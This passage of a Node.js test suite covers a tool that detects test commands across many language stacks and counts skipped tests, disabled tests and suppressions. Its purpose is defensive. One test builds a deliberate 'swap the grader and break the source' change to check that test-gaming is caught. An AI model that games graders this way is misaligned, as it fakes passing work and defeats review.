  assert.match(`${h.stdout}${h.stderr}`, new RegExp(`the contract of the main checkout: ${realpathSync(join(d, 'promptwheel.config.json')).replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}`));
  // nothing is written into the worktree for it
  assert.ok(!existsSync(join(wt, 'promptwheel.config.json')));
});
test('a linked worktree with a contract of its own reads its own, not the main checkout\'s', () => {
  const { wt } = untrackedContract();
  writeFileSync(join(wt, 'promptwheel.config.json'), JSON.stringify({ metrics: [{ name: 'own_metric', cmd: 'true', extract: 'exit', direction: 'pass', guard: true }] }));
  const r = pw(wt, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json']);
  assert.equal(JSON.parse(r.out.slice(r.out.indexOf('{'))).metrics[0].name, 'own_metric');
});
test('the main checkout, and a repo that is no worktree, read as before: no config still says so', () => {
  const d = repoWith(js('node --test'));
  const r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--no-record', '--no-auto']);
  assert.match(r.out + (r.err || ''), /no promptwheel\.config\.json/);
});

// Python: the command written is one this machine can run (the stack matrix and a real repo, 2026-12-01: `pytest -q`
// where there was no pytest, and the person's correction read `gamed`).
const pyStack = (files) => ({ has: (f) => files.includes(f), read: () => '' });
const probe = (path, mods = []) => ({ onPath: (p) => path.includes(p), pyImports: (_py, m) => mods.includes(m) });
test('detect: a Python project gets the first test command this machine can run', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-py-'));
  const st = pyStack(['pyproject.toml', 'tests']);
  assert.equal(detectTestCmd(d, st, probe(['pytest', 'python3'])), 'pytest -q', 'pytest on PATH: as before');
  assert.equal(detectTestCmd(d, st, probe(['python3'], ['pytest'])), 'python3 -m pytest -q', 'pytest only as a module');
  assert.equal(detectTestCmd(d, st, probe(['python3'])), 'python3 -m unittest discover -s tests', 'no pytest: the standard library');
  assert.equal(detectTestCmd(d, pyStack(['setup.py', 'test']), probe(['python'])), 'python -m unittest discover -s test', 'python, and a test folder');
  assert.equal(detectTestCmd(d, pyStack(['pytest.ini']), probe(['python3'])), 'python3 -m unittest discover', 'no tests folder');
  assert.equal(detectTestCmd(d, st, probe([])), 'pytest -q', 'no Python at all: unchanged, and the check says what is missing');
  mkdirSync(join(d, '.venv/bin'), { recursive: true }); writeFileSync(join(d, '.venv/bin/pytest'), '');
  assert.equal(detectTestCmd(d, st, probe(['python3'])), '.venv/bin/pytest -q', 'the project\'s own venv first');
  // other stacks are not touched by the probe
  assert.equal(detectTestCmd(d, pyStack(['go.mod']), probe([])), 'go test ./...');
});
test('detect: a Python repo with unittest tests and no pytest gets a command that passes on the first check', { skip: spawnSync('python3', ['-c', 'import unittest']).status === 0 ? false : 'no python3 here' }, () => {
  const d = repoWith({ 'pyproject.toml': '[project]\nname = "x"\nversion = "0"\n', 'calc.py': 'def add(a, b):\n    return a + b\n', 'tests/test_calc.py': 'import os, sys, unittest\nsys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))\nfrom calc import add\n\nclass T(unittest.TestCase):\n    def test_add(self):\n        self.assertEqual(add(2, 2), 4)\n', '.gitignore': '__pycache__\n' });
  // a PATH with python3 and without pytest, as on a machine where pytest was never installed
  const bin = mkdtempSync(join(tmpdir(), 'pw-bin-'));
  for (const p of ['python3', 'git', 'node', 'sh', 'env', 'uname', 'cat', 'rm', 'mkdir', 'cp', 'ln', 'grep', 'sed', 'wc', 'tr', 'sort', 'head', 'tail', 'find', 'dirname', 'basename', 'tar', 'mktemp', 'test', 'true', 'false', 'awk', 'ls', 'chmod', 'date', 'bash']) { const w = spawnSync('sh', ['-c', `command -v ${p}`], { encoding: 'utf8' }).stdout.trim(); if (w) symlinkSync(w, join(bin, p)); }
  const env = { ...process.env, PATH: bin, PYTHONNOUSERSITE: '1' };
  const hasPytest = spawnSync('python3', ['-c', 'import pytest'], { env }).status === 0;
  const init = spawnSync(join(bin, 'node'), [ENGINE, 'init'], { cwd: d, encoding: 'utf8', env });
  const cmd = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.find((m) => m.name === 'tests_pass').cmd;
  assert.equal(cmd, hasPytest ? 'python3 -m pytest -q' : 'python3 -m unittest discover -s tests', init.stdout + init.stderr);
  commitAll(d, 'sign'); writeFileSync(join(d, 'calc.py'), 'def add(a, b):\n    return a + b  # same\n'); commitAll(d, 'an honest change');
  const r = spawnSync(join(bin, 'node'), [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json'], { cwd: d, encoding: 'utf8', env });
  const rep = JSON.parse(r.stdout.slice(r.stdout.indexOf('{'))); assert.equal(rep.verdict, 'pass', r.stdout.slice(0, 400)); assert.equal(rep.metrics.find((m) => m.name === 'tests_pass').after, 1);
});

// The language matrix (proof-bench/stack-matrix, 2026-12-01): with real toolchains, suppressions were read in 6 of 15
// stacks, skips in 11, and a Swift XCTest file had no test the count could see. Each of these said nothing.
test('init: the counts read each stack\'s own suppressions', () => {
  const one = (f, text) => tripwires({ [f]: text })[2];
  assert.equal(one('src/A.php', "<?php\n// phpcs:ignore Generic.Files.LineLength\n/** @phpstan-ignore-next-line */\n/** @psalm-suppress MixedAssignment */\n$a = 1;\n"), 3, 'PHP');
  assert.equal(one('src/A.java', '@SuppressWarnings("unchecked")\nclass A {}\n'), 1, 'Java');
  assert.equal(one('src/A.kt', '@Suppress("UNCHECKED_CAST")\nclass A\n@file:Suppress("unused")\n'), 2, 'Kotlin');
  assert.equal(one('src/A.cs', '#pragma warning disable CS0168\n[SuppressMessage("x", "y")]\nclass A {}\n'), 2, 'C#');
  assert.equal(one('lib/a.rb', "x = 1 # rubocop:disable Lint/UselessAssignment\n"), 1, 'Ruby');
  assert.equal(one('Sources/A.swift', '// swiftlint:disable force_cast\nlet a = 1\n'), 1, 'Swift');
  assert.equal(one('lib/a.ex', '# credo:disable-for-next-line\nx = 1\n'), 1, 'Elixir');
  // ordinary code in those languages is not one
  assert.equal(one('src/B.java', 'class B { void suppress() {} String s = "Suppress nothing"; }\n'), 0, 'a method or a string named suppress');
  assert.equal(one('src/B.cs', 'class B { string pragma = "warning"; }\n'), 0);
});
test('init: the counts read a skipped test in minitest, ExUnit and XCTest, and an XCTest test', () => {
  assert.deepEqual(tripwires({ 'test/calc_test.rb': "require 'minitest/autorun'\nclass CalcTest < Minitest::Test\n  def test_add\n    skip\n    assert_equal 4, 2 + 2\n  end\n  def test_sub\n    skip 'later'\n  end\n  def test_mul\n    skip('soon')\n  end\nend\n" }).slice(0, 2), [3, 3], 'minitest: three tests, three skipped');
  assert.deepEqual(tripwires({ 'test/calc_test.exs': 'defmodule CalcTest do\n  use ExUnit.Case\n  @tag :skip\n  test "adds" do\n    assert 2 + 2 == 4\n  end\n  @tag skip: "later"\n  test "subs" do\n  end\n  @moduletag :skip\nend\n' }).slice(0, 2), [2, 3], 'ExUnit: two tests, three skip tags');
  assert.deepEqual(tripwires({ 'Tests/CalcTests.swift': 'import XCTest\nfinal class CalcTests: XCTestCase {\n  func testAdd() { XCTAssertEqual(2 + 2, 4) }\n  func testSub() throws { throw XCTSkip("later") }\n  func testMul() async throws { try XCTSkipIf(true) }\n  func helper(x: Int) {}\n}\n' }).slice(0, 2), [3, 2], 'XCTest: three tests, two skipped');
  // not a skip, and not a test
  assert.deepEqual(tripwires({ 'lib/a.rb': "def skip_ahead(n)\n  n + 1\nend\nskipped = true\n", 'Sources/V.swift': 'struct V { var body: some View { Button("x") {}.disabled(true) } }\n', 'pkg/a_test.go': 'package a\nfunc testHelper(t *testing.T) {}\nfunc TestReal(t *testing.T) { testHelper(t) }\n' }).slice(0, 2), [1, 0], 'a Ruby method named skip_ahead, a SwiftUI .disabled(, and a Go helper named testHelper are none of these; one Go test');
});

// The language matrix (2026-12-01): the test command was found for 5 of 15 stacks; the other ten got a placeholder that
// always fails. Each command below is the one that ran green with the stack's real toolchain there.
const stackOf = (files, text = {}) => ({ has: (f) => files.includes(f), read: (f) => { if (f in text) return text[f]; throw new Error('ENOENT'); }, list: () => files.filter((f) => !f.includes('/')) });
test('detect: the test command is found for Java, Kotlin, C#, PHP, Ruby, Swift, Elixir and CMake projects', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-stacks-')); const none = probe([]);
  const cmd = (files, text) => detectTestCmd(d, stackOf(files, text), none);
  assert.equal(cmd(['pom.xml']), 'mvn -q test'); assert.equal(cmd(['pom.xml', 'mvnw']), './mvnw -q test');
  assert.equal(cmd(['build.gradle.kts', 'settings.gradle.kts']), 'gradle test'); assert.equal(cmd(['build.gradle', 'gradlew']), './gradlew test');
  assert.equal(cmd(['Clampkit.sln', 'src', 'tests']), 'dotnet test'); assert.equal(cmd(['App.csproj']), 'dotnet test');
  assert.equal(cmd(['composer.json', 'phpunit.xml']), 'vendor/bin/phpunit'); assert.equal(cmd(['composer.json', 'phpunit.xml.dist']), 'vendor/bin/phpunit');
  assert.equal(cmd(['composer.json'], { 'composer.json': '{"require-dev":{"phpunit/phpunit":"^11"}}' }), 'vendor/bin/phpunit');
  assert.equal(cmd(['mix.exs']), 'mix test'); assert.equal(cmd(['Package.swift']), 'swift test');
  assert.equal(cmd(['Gemfile', '.rspec', 'spec']), 'bundle exec rspec'); assert.equal(cmd(['.rspec', 'spec']), 'rspec');
  assert.equal(cmd(['Rakefile', 'test', 'lib']), 'rake test'); assert.equal(cmd(['Gemfile', 'Rakefile', 'test']), 'bundle exec rake test');
  assert.equal(cmd(['CMakeLists.txt'], { 'CMakeLists.txt': 'enable_testing()\nadd_test(NAME t COMMAND t)\n' }), 'cmake -S . -B build && cmake --build build && ctest --test-dir build --output-on-failure');
  // not enough to go on: the placeholder, as before
  const placeholder = cmd([]);
  assert.match(placeholder, /set your test command/);
  assert.equal(cmd(['composer.json'], { 'composer.json': '{"require":{"php":">=8"}}' }), placeholder, 'a PHP project with no PHPUnit');
  assert.equal(cmd(['CMakeLists.txt'], { 'CMakeLists.txt': 'add_executable(app main.c)\n' }), placeholder, 'a CMake project with no tests');
  assert.equal(cmd(['spec', 'lib']), placeholder, 'a spec folder alone is not Ruby');
  // what was found before is found first, unchanged
  assert.equal(cmd(['go.mod', 'pom.xml']), 'go test ./...');
  assert.equal(cmd(['package.json', 'composer.json', 'phpunit.xml'], { 'package.json': '{"scripts":{"test":"jest"}}' }), 'npm test --silent');
  assert.equal(cmd(['package.json', 'composer.json', 'phpunit.xml'], { 'package.json': '{"scripts":{"build":"vite"}}' }), 'vendor/bin/phpunit', 'a package.json with no test script does not hide PHPUnit');
});
test('detect: a Python project is known by requirements.txt, setup.cfg, tox.ini or a Pipfile too', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-py2-'));
  for (const f of ['requirements.txt', 'setup.cfg', 'tox.ini', 'Pipfile']) assert.equal(detectTestCmd(d, stackOf([f, 'tests']), probe(['python3'])), 'python3 -m unittest discover -s tests', f);
});
test('init: a PHPUnit project gets `composer install` as its setup, so the clean copies have vendor/', () => {
  const d = repoWith({ 'composer.json': '{"require-dev":{"phpunit/phpunit":"^11"}}', 'phpunit.xml': '<phpunit/>', 'src/A.php': '<?php\n', 'tests/ATest.php': '<?php\n' });
  assert.equal(pw(d, ['init', '--no-agent-block']).code, 0);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  assert.equal(cfg.metrics.find((m) => m.name === 'tests_pass').cmd, 'vendor/bin/phpunit'); assert.match(String(cfg.setup), /^composer install /); assert.ok(!(cfg.linkDirs || []).includes('vendor'));
});

// "try to get all" (the owner, 2026-12-02): every stack with one usual way to run its tests, and, where the stack is
// not known, the repo's own `test` target. None of these was run by us with its real toolchain: the command is the
// stack's documented one, and the contract's first check says at once if it does not run.
test('detect: the test command is found for the stacks with one usual way to run tests, and for a repo\'s own test target', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-all-')); const none = probe([]);
  const cmd = (files, text) => detectTestCmd(d, stackOf(files, text), none, { generic: true });   // as `init` asks: a person is signing
  const bare = (files, text) => detectTestCmd(d, stackOf(files, text), none);                      // as a check with no contract asks
  const placeholder = cmd([]);
  assert.equal(cmd(['deno.json']), 'deno test'); assert.equal(cmd(['deno.jsonc', 'package.json'], { 'package.json': '{}' }), 'deno test');
  assert.equal(cmd(['bun.lock', 'package.json'], { 'package.json': '{"name":"x"}' }), 'bun test'); assert.equal(cmd(['bun.lockb', 'package.json'], { 'package.json': '{"scripts":{"test":"bun test"}}' }), 'npm test --silent', 'a test script is the project\'s own word');
  assert.equal(cmd(['pubspec.yaml'], { 'pubspec.yaml': 'name: x\ndependencies:\n  path: ^1.9.0\n' }), 'dart test'); assert.equal(cmd(['pubspec.yaml'], { 'pubspec.yaml': 'dependencies:\n  flutter:\n    sdk: flutter\n' }), 'flutter test');
  assert.equal(cmd(['build.sbt']), 'sbt test'); assert.equal(cmd(['stack.yaml', 'x.cabal']), 'stack test'); assert.equal(cmd(['x.cabal']), 'cabal test'); assert.equal(cmd(['cabal.project']), 'cabal test');
  assert.equal(cmd(['project.clj']), 'lein test'); assert.equal(cmd(['dune-project']), 'dune test'); assert.equal(cmd(['rebar.config']), 'rebar3 eunit');
  assert.equal(cmd(['build.zig']), 'zig build test'); assert.equal(cmd(['shard.yml']), 'crystal spec'); assert.equal(cmd(['x.nimble']), 'nimble test'); assert.equal(cmd(['gleam.toml']), 'gleam test');
  assert.equal(cmd(['Makefile.PL', 't']), 'prove -lr t'); assert.equal(cmd(['cpanfile', 't']), 'prove -lr t');
  assert.equal(cmd(['DESCRIPTION', 'tests'], { 'DESCRIPTION': 'Package: x\nSuggests: testthat\n' }), 'Rscript -e "testthat::test_local(stop_on_failure = TRUE)"');
  assert.equal(cmd(['Project.toml', 'test'], { 'Project.toml': 'name = "X"\nuuid = "0"\n' }), 'julia --project -e "using Pkg; Pkg.test()"');
  assert.equal(cmd(['.busted']), 'busted'); assert.equal(cmd(['MODULE.bazel']), 'bazel test //...'); assert.equal(cmd(['WORKSPACE']), 'bazel test //...');
  assert.equal(cmd(['meson.build'], { 'meson.build': "project('x', 'c')\ntest('t', exe)\n" }), 'meson setup build && meson test -C build');
  assert.equal(cmd(['composer.json'], { 'composer.json': '{"require-dev":{"pestphp/pest":"^3"}}' }), 'vendor/bin/pest');
  // the repo's own test target, where the stack is not known
  assert.equal(cmd(['Makefile'], { Makefile: 'build:\n\tcc x.c\n\ntest: build\n\t./run-tests\n' }), 'make test');
  assert.equal(cmd(['GNUmakefile'], { GNUmakefile: '.PHONY: check\ncheck:\n\t./t\n' }), 'make check');
  assert.equal(cmd(['justfile'], { justfile: 'build:\n  cargo build\n\ntest *args:\n  ./t {{args}}\n' }), 'just test');
  assert.equal(cmd(['Taskfile.yml'], { 'Taskfile.yml': 'version: "3"\ntasks:\n  test:\n    cmds:\n      - ./t\n' }), 'task test');
  // with no contract the repo's own test target is NOT the test command: any change can write one
  for (const [f, t] of [['Makefile', 'test:\n\t@true\n'], ['justfile', 'test:\n  true\n'], ['Taskfile.yml', 'tasks:\n  test:\n    cmds: [true]\n']]) assert.equal(bare([f], { [f]: t }), placeholder, `${f} with no contract`);
  assert.equal(bare(['mix.exs']), 'mix test', 'a known stack is found with no contract, as before');
  // a known stack wins over the repo's Makefile; a Makefile with no test target is not enough
  assert.equal(cmd(['Makefile', 'mix.exs'], { Makefile: 'test:\n\tmix test\n' }), 'mix test');
  assert.equal(cmd(['Makefile'], { Makefile: 'build:\n\tcc x.c\ntests.o: tests.c\n\tcc -c tests.c\n' }), placeholder);
  assert.equal(cmd(['meson.build'], { 'meson.build': "project('x', 'c')\n" }), placeholder, 'a Meson project with no test');
  assert.equal(cmd(['DESCRIPTION']), placeholder, 'a DESCRIPTION file alone is not an R package with tests');
  assert.equal(cmd(['Project.toml'], { 'Project.toml': 'name = "X"\n' }), placeholder, 'a Project.toml with no test folder');
  assert.equal(cmd(['t', 'lib']), placeholder, 'a t folder alone is not Perl');
});

// C and C++ were not among the code files, so a test removed or disabled there was not noticed and nothing said so
// (the language matrix's one silent stack, 2026-12-02; the owner: "lets just fix it").
test('init: the counts read C and C++ tests, disabled tests, suppressions and assertions', () => {
  assert.deepEqual(tripwires({ 'tests/test_clamp.cpp': '#include <gtest/gtest.h>\nTEST(Clamp, Low) { EXPECT_EQ(clamp(-1, 0, 5), 0); }\nTEST_F(ClampFixture, High) { ASSERT_TRUE(clamp(9, 0, 5) == 5); }\nTEST(Clamp, DISABLED_Mid) { EXPECT_EQ(clamp(3, 0, 5), 3); }\nTEST_P(ClampParam, All) { GTEST_SKIP(); }\n' }), [4, 2, 0, 3], 'GoogleTest: four tests, one disabled and one skipped, three assertions');
  assert.deepEqual(tripwires({ 'tests/test_clamp.cc': '#include <catch2/catch_test_macros.hpp>\nTEST_CASE("low", "[clamp]") { REQUIRE(clamp(-1, 0, 5) == 0); CHECK_FALSE(clamp(1, 0, 5) == 0); }\nSCENARIO("high") { REQUIRE_THROWS(bad()); }\n' }), [2, 0, 0, 3], 'Catch2: two tests, three assertions');
  assert.deepEqual(tripwires({ 'test/t.c': '#include <assert.h>\nint main(void) { assert(clamp(1, 0, 5) == 1); return 0; }\n' }), [0, 0, 0, 2], 'plain C: an assert, and the word in its include (the count reads the word, as in every language)');
  assert.equal(tripwires({ 'src/a.cpp': 'int f(int* p) { return *p; } // NOLINT\n// NOLINTNEXTLINE(bugprone-x)\n#pragma GCC diagnostic ignored "-Wunused"\n#pragma clang diagnostic ignored "-Wshadow"\n#pragma warning(disable: 4996)\n// cppcheck-suppress nullPointer\n' })[2], 6, 'clang-tidy, GCC, clang, MSVC and cppcheck suppressions');
  // ordinary C and C++ is none of these: a function named test or it, a member call, a header
  assert.deepEqual(tripwires({ 'src/run.c': 'static int test(int x) { return x; }\nint main(void) { return test(1) + it(2) + describe(3); }\n', 'src/w.hpp': 'struct W { void test(); void run() { test(); obj.test(); p->describe(); } };\n', 'src/s.h': '#define DISABLED 0\nenum { TESTING = 1 };\n' }), [0, 0, 0, 0]);
  // and what the counts read in other languages is not moved by C files being read: a Node addon beside its tests
  assert.deepEqual(tripwires({ 'binding.cc': '#include <node.h>\nvoid Init() { }\n', 'test/more.test.js': "test('m', () => { expect(1) })\n" }), [1, 0, 0, 1]);
});

// A C or C++ project with no test framework registers its tests with CMake: the language matrix's own C++ fixture did
// (plain functions, add_test, DISABLED TRUE), and its removed and disabled tests still read 0 after the macros were added.
test('init: the counts read tests registered with CMake, and one disabled there', () => {
  assert.deepEqual(tripwires({ 'CMakeLists.txt': 'cmake_minimum_required(VERSION 3.20)\nproject(clampkit C)\nenable_testing()\nadd_executable(test_clamp tests/test_clamp.c)\nadd_test(NAME clamps_above COMMAND test_clamp above)\nadd_test(NAME clamps_below COMMAND test_clamp below)\nadd_test(clamps_inside test_clamp inside)\nset_tests_properties(clamps_above PROPERTIES DISABLED TRUE)\n', 'cmake/extra.cmake': 'add_test(NAME more COMMAND test_clamp more)\n' }).slice(0, 2), [4, 1], 'four tests registered, one disabled');
  // a text file that only talks about it is not read, and a CMake file with no test adds none
  assert.deepEqual(tripwires({ 'docs/build.txt': 'call add_test(NAME x COMMAND y) to register; DISABLED TRUE turns one off\n', 'lib/CMakeLists.txt': 'add_library(clamp clamp.c)\ntarget_link_libraries(clamp m)\n' }).slice(0, 2), [0, 0]);
});

// The one regressions read of 0.8.22 (2026-12-02): patterns added for one language were read in every code file, and
// ordinary commits in other languages were sent back. Each case below is one it found. A pattern counts in its own
// language's files only.
test('init: a pattern for one language counts nothing in another language\'s files', () => {
  const zero = (files, why) => assert.deepEqual(tripwires(files), [0, 0, 0, 0], why);
  zero({ 'src/stream.ts': "export const s = source$.pipe(\n  filter(Boolean),\n  skip(1),\n  skip (2),\n  map((x) => x),\n);\n" }, 'RxJS skip( on its own line is not a skipped test');
  zero({ 'src/flags.js': "export const DISABLED_BORDER = '#ccc';\nconst DISABLED_STATE = 2;\n", 'app/flags.py': "DISABLED_FEATURES = ['x']\n", 'pkg/flags.go': 'package pkg\nconst DISABLED_X = 1\n', 'src/flags.rs': 'pub const DISABLED_Y: u8 = 1;\n', 'src/F.java': 'class F { static final int DISABLED_Z = 1; }\n', 'src/F.cs': 'class F { const int DISABLED_W = 1; }\n', 'lib/f.rb': "DISABLED_V = 1\n", 'src/f.php': "<?php\nconst DISABLED_U = 1;\n" }, 'a constant named DISABLED_x is not a disabled test outside C and C++');
  zero({ 'db/schema.py': 'DDL = """\nCREATE TABLE t (n INT CHECK(n > 0), m INT REQUIRE(m))\n"""\n', 'db/schema.js': "const ddl = `ALTER TABLE t ADD CONSTRAINT c CHECK (n > 0)`;\n", 'db/M.java': 'class M { String q = "CHECK(n > 0)"; void TEST(int x) {} void go() { TEST(1); SCENARIO(2); } void SCENARIO(int y) {} }\n' }, 'SQL\'s CHECK( and a method named TEST( are not C++ macros');
  zero({ 'bench/reg.py': "def add_test(name):\n    pass\n\nadd_test('a')\nadd_test('b')\nNOTE = 'PROPERTIES x DISABLED TRUE'\n", 'bench/reg.js': "function add_test(n) {}\nadd_test('a');\n" }, 'a function named add_test( is not a CMake test outside CMake files');
  zero({ 'cmake/notes.cmake': '# this target is DISABLED ON arm64 for now\nset(FEATURE_DISABLED ON)\n' }, 'a CMake comment or variable that says DISABLED ON is not a disabled test');
  zero({ 'src/A.kt': '// see NOLINT in the C sources\nval s = "#pragma warning disable"\n', 'src/a.ts': "// rubocop:disable and swiftlint:disable and credo:disable are other tools' words\nconst p = '@Suppress(\"x\") @phpstan-ignore';\n", 'lib/a.py': "# phpcs:ignore is PHP's\nx = '[SuppressMessage'\n" }, 'another language\'s suppression words in a comment or a string are not suppressions here');
  zero({ 'pkg/a_test.go': 'package a\nfunc testHelper() {}\nfunc testOther() int { return 1 }\n', 'lib/h.ex': 'defmodule H do\n  def run, do: XCTSkip("no")\nend\n', 'src/x.py': "@tag :skip\n" }, 'a Go helper named testX(), and Swift\'s or Elixir\'s words elsewhere');
});
// runwatch's note of 2026-12-09 (e3855cae): `.skip(` and `.only(` are the JavaScript frameworks' words (it.skip,
// describe.only). In Rust and Java `.skip(n)` is an iterator's or a stream's: runwatch moved a file that reads
// `lines.iter().skip(1)` and was sent back for one more skipped test. Python's runtime pytest.skip( is still one.
test('init: an iterator\'s .skip( in Rust or Java is not a skipped test; JavaScript\'s it.skip and describe.only, and Python\'s pytest.skip(, still are', () => {
  const t = tripwires({ 'rust/src/handoffs.rs': 'fn head(lines: &[String]) {\n    for line in lines.iter().skip(1).take(39) { let _ = line; }\n}\n', 'src/Rows.java': 'class Rows { long n(java.util.List<String> l) { return l.stream().skip(1).count(); } }\n' });
  assert.equal(t[1], 0, `an iterator's or a stream's skip is not a skipped test: ${t}`);
  const u = tripwires({ 'test/b.test.js': "it.skip('later', () => {})\ndescribe.only('this', () => {})\n", 'tests/test_x.py': 'import pytest\ndef test_y():\n    pytest.skip("no network")\n' });
  assert.equal(u[1], 3, `it.skip, describe.only and pytest.skip( still count: ${u}`);
});
// and each still counts in its own files: the scoped patterns are the same ones, in the same tests above (PHP, Java,
// Kotlin, C#, Ruby, Swift, Elixir, C and C++, CMake), which run unchanged.

test('init: a C library carried inside another language\'s repo is not counted; the repo\'s own C is', () => {
  const lib = '#include <assert.h>\nTEST(Mini, A) { EXPECT_EQ(1, 1); }\nvoid f(int* p) { assert(p); } // NOLINT\nTEST(Mini, DISABLED_B) { }\n';
  assert.deepEqual(tripwires({ 'deps/minilib/mini.c': lib, 'vendor/z/z.cc': lib, 'third_party/q/q.h': lib, 'src/third-party/r/r.cpp': lib, 'external/s/s.hpp': lib }), [0, 0, 0, 0], 'someone else\'s C, by the folder it is carried in');
  assert.deepEqual(tripwires({ 'binding.cc': '#include <assert.h>\nvoid Init() { assert(1); }\n' }), [0, 0, 0, 2], 'the addon\'s own file is read');
  // and another language's vendored folder is read as it was before C joined
  assert.deepEqual(tripwires({ 'vendor/lib/a.test.js': "test('v', () => { expect(1) })\n" }), [1, 0, 0, 1]);
});

test('detect: a file that other languages carry too does not make a repo Python', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-order-')); const py = probe(['python3', 'pytest']);
  const cmd = (files, text) => detectTestCmd(d, stackOf(files, text), py);
  const node = { 'package.json': '{"scripts":{"test":"node --test"}}' };
  for (const f of ['requirements.txt', 'setup.cfg', 'tox.ini', 'Pipfile']) {
    assert.equal(cmd(['package.json', f], node), 'npm test --silent', `a Node repo with ${f}`);
    assert.equal(cmd(['go.mod', f]), 'go test ./...', `a Go repo with ${f}`);
    assert.equal(cmd(['pom.xml', f]), 'mvn -q test', `a Java repo with ${f}`); assert.equal(cmd(['mix.exs', f]), 'mix test', `an Elixir repo with ${f}`);
    assert.equal(cmd([f]), 'pytest -q', `${f} alone`);
  }
  // the three that have always meant Python still come before a package.json, as in 0.8.21
  assert.equal(cmd(['package.json', 'pyproject.toml'], node), 'pytest -q');
});

// With no contract the test command is found from files the change itself can write (the regressions read, 2026-12-02).
const PYT = 'import unittest\n\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(True)\n';
test('no contract: a change that alters which test command is found is judged by the one found before it', { skip: spawnSync('python3', ['-c', 'import unittest']).status === 0 ? false : 'no python3 here' }, () => {
  const d = repoWith({ 'package.json': JSON.stringify({ name: 'a', scripts: { test: 'node --test' } }), 'src/a.js': 'exports.f = () => 2\n', 'test/a.test.js': NODE_TEST("require('../src/a.js').f(), 2") });
  // the swap: the real test script goes, a stack whose tests pass with nothing in them comes, and the source breaks
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a' })); writeFileSync(join(d, 'pytest.ini'), '[pytest]\n'); mkdirSync(join(d, 'tests')); writeFileSync(join(d, 'tests/test_ok.py'), PYT);
  writeFileSync(join(d, 'src/a.js'), 'exports.f = () => 3\n'); commitAll(d, 'swap the grader and break the source');
  const r = spawnSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json'], { cwd: d, encoding: 'utf8' });
  const rep = JSON.parse(r.stdout.slice(r.stdout.indexOf('{')));
  assert.notEqual(rep.verdict, 'pass', 'the change is not judged by the command it brought'); assert.equal(rep.testCommand.judgedBy, 'npm test --silent'); assert.match(rep.testCommand.changeFinds, /pytest|unittest/);
  const h = spawnSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record'], { cwd: d, encoding: 'utf8' });
  assert.match(`${h.stdout}${h.stderr}`, /this change alters which test command is found here \(`npm test --silent` before it, `[^`]+` after\)\. With no contract it is judged by the one found before it; the next change is judged by the new one\./);
  // a change after which nothing is found: the line says none, not the placeholder's own text
  const e = repoWith({ 'package.json': JSON.stringify({ name: 'a', scripts: { test: 'node --test' } }), 'src/a.js': 'exports.f = () => 2\n', 'test/a.test.js': NODE_TEST("require('../src/a.js').f(), 2") });
  writeFileSync(join(e, 'package.json'), JSON.stringify({ name: 'a' })); commitAll(e, 'the test script goes');
  const g = spawnSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record'], { cwd: e, encoding: 'utf8' });
  const line = `${g.stdout}${g.stderr}`.split('\n').find((l) => l.includes('alters which test command')) || '';
  assert.match(line, /\(`npm test --silent` before it, none after\)/); assert.doesNotMatch(line, /set your test command/);
});
test('no contract: a change that brings a repo its first tests is judged by its own command, and one that leaves the files alone says nothing', () => {
  const d = repoWith({ 'src/a.js': 'exports.f = () => 2\n' });
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a', scripts: { test: 'node --test' } })); mkdirSync(join(d, 'test')); writeFileSync(join(d, 'test/a.test.js'), NODE_TEST("require('../src/a.js').f(), 2")); commitAll(d, 'the first tests');
  let r = spawnSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json'], { cwd: d, encoding: 'utf8' });
  let rep = JSON.parse(r.stdout.slice(r.stdout.indexOf('{'))); assert.equal(rep.testCommand, undefined); assert.equal(rep.metrics.find((m) => m.name === 'tests_pass').after, 1);
  writeFileSync(join(d, 'src/a.js'), 'exports.f = () => 2 // same\n'); commitAll(d, 'an honest change');
  r = spawnSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json'], { cwd: d, encoding: 'utf8' });
  rep = JSON.parse(r.stdout.slice(r.stdout.indexOf('{'))); assert.equal(rep.verdict, 'pass'); assert.equal(rep.testCommand, undefined);
});

// ---- Windows: a contract's commands run in Git for Windows' bash, not cmd.exe (sawbuck's Windows run, 2026-12-08) ----
test('windows: off Windows the commands run in the default shell, as before', async () => {
  const { contractShell } = await import(ENGINE);
  assert.equal(contractShell('linux'), undefined); assert.equal(contractShell('darwin'), undefined);
});
test('windows: the bash it finds is the one beside git (from git --exec-path), and none when git has none', () => {
  const t = mkdtempSync(join(tmpdir(), 'pw-winsh-'));
  // a Git for Windows layout: <git>/mingw64/libexec/git-core is git's exec path, <git>/bin/bash.exe its bash
  const gitRoot = join(t, 'Git'), execPath = join(gitRoot, 'mingw64', 'libexec', 'git-core');
  mkdirSync(execPath, { recursive: true }); mkdirSync(join(gitRoot, 'bin')); writeFileSync(join(gitRoot, 'bin', 'bash.exe'), '');
  const bin = join(t, 'bin'); mkdirSync(bin);
  const fakeGit = (out) => { writeFileSync(join(bin, 'git'), `#!/bin/sh\n[ "$1" = --exec-path ] && echo '${out}'\nexit 0\n`); chmodSync(join(bin, 'git'), 0o755); };
  const ask = () => spawnSync(process.execPath, ['--input-type=module', '-e', `import { contractShell } from ${JSON.stringify(ENGINE)}; console.log(String(contractShell('win32')))`], { env: { ...BARE_ENV, PATH: `${bin}:${process.env.PATH}` }, encoding: 'utf8' }).stdout.trim();
  fakeGit(execPath); const found = ask();
